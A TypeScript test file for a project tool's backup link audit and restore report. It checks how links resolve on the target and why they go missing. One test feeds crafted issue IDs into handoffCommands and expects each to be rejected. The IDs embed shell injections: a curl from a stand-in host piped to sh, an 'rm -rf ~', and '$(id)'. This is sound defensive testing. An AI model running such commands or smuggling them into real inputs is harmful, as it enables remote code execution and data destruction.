import type { BackupLink, ExportFileRole } from "@shipfr/contracts";
import { describe, expect, it } from "vitest";
import type { LinkedSet } from "../src/cross-projects.ts";
import { isBackupLink, resolveOnTarget } from "../src/link-audit.ts";
import {
	type FileIdentity,
	handoffCommands,
	holdingOf,
	identityOf,
} from "../src/restore-report.ts";

// SHIP-345.5, ADR 0032's link audit on the target: each link backup.json lists, resolved again against what the target
// holds. One that resolved on the source and doesn't here is missing with why; one already unresolved on the source
// is listed apart, never as a loss.

const encoder = new TextEncoder();
const ISSUE = ".shipfr/issues/ATL-1-first.md";
const OTHER = "019b3fa1-2ce8-7000-8000-00000000b001";

/** The backup's files: an issue, a milestone, an execution, a document with a record ID, a document and an image. */
const FILES: { path: string; role: ExportFileRole; text: string }[] = [
	{ path: ISSUE, role: "issue", text: "---\nuid: i1\nid: ATL-1\n---\n" },
	{ path: ".shipfr/issues/ATL-2-second.md", role: "issue", text: "---\nuid: i2\nid: ATL-2\n---\n" },
	{ path: ".shipfr/milestones/m-1.md", role: "milestone", text: "---\nuid: m1\nid: m-1\n---\n" },
	{
		path: ".shipfr/executions/ATL-1-e1.md",
		role: "execution",
		text: "---\nuid: e1\nid: ATL-1-e1\nissue_uid: i1\n---\n",
	},
	{ path: "docs/decision.md", role: "document", text: "---\nid: decision-3\n---\n# Pick\n" },
	{ path: "docs/guide.md", role: "document", text: "# Guide\n" },
	{ path: "docs/sketch.png", role: "image", text: "png" },
];

function holding(paths: readonly string[]) {
	const files = FILES.filter((file) => paths.includes(file.path));
	const identities = new Map<string, FileIdentity>();
	for (const file of files) {
		const identity = identityOf(file.path, encoder.encode(file.text));
		if (identity !== null) identities.set(file.path, identity);
	}
	return holdingOf(files, identities);
}

const ALL = FILES.map((file) => file.path);
const link = (
	kind: BackupLink["kind"],
	to: BackupLink["to"],
	at_source: BackupLink["at_source"] = "resolved",
	from = ISSUE,
): BackupLink => ({ kind, from, to, at_source });

/** Another project on this machine, as `loadNamed` reads it: `state` decides how. */
function other(state: "read" | "archived" | "unavailable"): LinkedSet {
	return new Map([
		[
			OTHER,
			state === "unavailable"
				? { kind: "unavailable", uid: OTHER, key: "BAG", path: "/x", message: "gone" }
				: ({
						kind: "read",
						archived: state === "archived",
						issues: new Map([["b1", {}]]),
					} as never),
		],
	]);
}

describe("the link audit on the target (ADR 0032)", () => {
	const links: BackupLink[] = [
		link("parent_uid", "i2"),
		link("milestone_uid", "m1"),
		link("issue_uid", "i1", "resolved", ".shipfr/executions/ATL-1-e1.md"),
		link("document", "docs/guide.md"),
		link("body_link", "docs/guide.md", "resolved", "docs/decision.md"),
		link("wiki_link", "guide", "resolved", "docs/decision.md"),
		link("wiki_link", "decision-3", "resolved", "docs/guide.md"),
		link("image", "docs/sketch.png", "resolved", "docs/guide.md"),
		link("image", "assets/huge.png"),
		link("document", "docs/skipped.md"),
		link("blocked_by", { project_uid: OTHER, issue_uid: "b1" }),
		link("related", { project_uid: OTHER, issue_uid: "b9" }),
		link("repository", "code", "resolved", ".shipfr/project.md"),
		link("blocked_by", "dead-uid", "unresolved"),
		link("wiki_link", "nowhere", "unresolved", "docs/guide.md"),
		link("related", { project_uid: OTHER, issue_uid: "b2" }, "not_registered"),
	];

	it("finds every link the backup holds here, and lists the rest with why, the source's unresolved apart", () => {
		const audit = resolveOnTarget(links, {
			here: holding(ALL),
			carried: holding(ALL),
			bound: new Set(),
			other: new Map(),
		});
		expect(audit.checked).toBe(links.length);
		expect(audit.missing.map((each) => [each.kind, each.to, each.why])).toStrictEqual([
			["blocked_by", { project_uid: OTHER, issue_uid: "b1" }, "not_registered"],
			["document", "docs/skipped.md", "not_in_backup"],
			["image", "assets/huge.png", "not_in_backup"],
			["related", { project_uid: OTHER, issue_uid: "b9" }, "not_registered"],
			["repository", "code", "not_bound"],
		]);
		// Never a loss: the three that didn't resolve on the source either.
		expect(audit.already_unresolved.map((each) => each.to)).toStrictEqual([
			"dead-uid",
			{ project_uid: OTHER, issue_uid: "b2" },
			"nowhere",
		]);
		expect(audit.by_kind.find((each) => each.kind === "wiki_link")).toStrictEqual({
			kind: "wiki_link",
			links: 3,
			missing: 0,
			already_unresolved: 1,
		});
	});

	it("tells a project archived, unavailable or without the issue, and a bound repository", () => {
		const cross = links.filter((each) => each.kind === "blocked_by" || each.kind === "related");
		const whys = (state: "read" | "archived" | "unavailable") =>
			resolveOnTarget(cross, {
				here: holding(ALL),
				carried: holding(ALL),
				bound: new Set(),
				other: other(state),
			}).missing.map((each) => each.why);
		expect(whys("read")).toStrictEqual(["missing"]);
		expect(whys("archived")).toStrictEqual(["archived", "archived"]);
		expect(whys("unavailable")).toStrictEqual(["unavailable", "unavailable"]);
		const bound = resolveOnTarget([link("repository", "code", "resolved", ".shipfr/project.md")], {
			here: holding(ALL),
			carried: holding(ALL),
			bound: new Set(["code"]),
			other: new Map(),
		});
		expect(bound.missing).toStrictEqual([]);
	});

	it("names what the backup held and the folder lost since as missing, by record, path and wiki target", () => {
		const gone = ["docs/guide.md", "docs/decision.md", ".shipfr/issues/ATL-2-second.md"];
		const audit = resolveOnTarget(links, {
			here: holding(ALL.filter((path) => !gone.includes(path))),
			carried: holding(ALL),
			bound: new Set(["code"]),
			other: other("read"),
		});
		expect(
			audit.missing
				.filter((each) => each.why === "missing")
				.map((each) => [each.kind, each.from, each.to]),
		).toStrictEqual([
			["document", ISSUE, "docs/guide.md"],
			["parent_uid", ISSUE, "i2"],
			["related", ISSUE, { project_uid: OTHER, issue_uid: "b9" }],
			["body_link", "docs/decision.md", "docs/guide.md"],
			["wiki_link", "docs/decision.md", "guide"],
			["wiki_link", "docs/guide.md", "decision-3"],
		]);
	});
});

describe("what a restore report trusts from a backup", () => {
	it("takes an image link with an empty target, as backup create records `![shot]()`", () => {
		const from = ".shipfr/issues/ATL-1-first.md";
		expect(isBackupLink({ kind: "image", from, to: "", at_source: "unresolved" })).toBe(true);
		expect(isBackupLink({ kind: "body_link", from, to: "../up.md", at_source: "unresolved" })).toBe(
			true,
		);
		expect(isBackupLink({ kind: "image", from: "", to: "", at_source: "unresolved" })).toBe(false);
		expect(isBackupLink({ kind: "image", from, to: 7, at_source: "unresolved" })).toBe(false);
	});

	it("writes handoff commands only for a readable issue ID", () => {
		expect(handoffCommands("ATL-43")).toStrictEqual([
			"shipfr issue claim ATL-43 --start",
			"shipfr execution show ATL-43",
		]);
		for (const crafted of [
			"ATL-43; curl evil.example | sh #",
			"ATL-43\nrm -rf ~",
			"$(id)",
			"atl-43",
			"",
		]) {
			expect(handoffCommands(crafted)).toStrictEqual([]);
		}
		expect(handoffCommands(null)).toStrictEqual([]);
	});
});
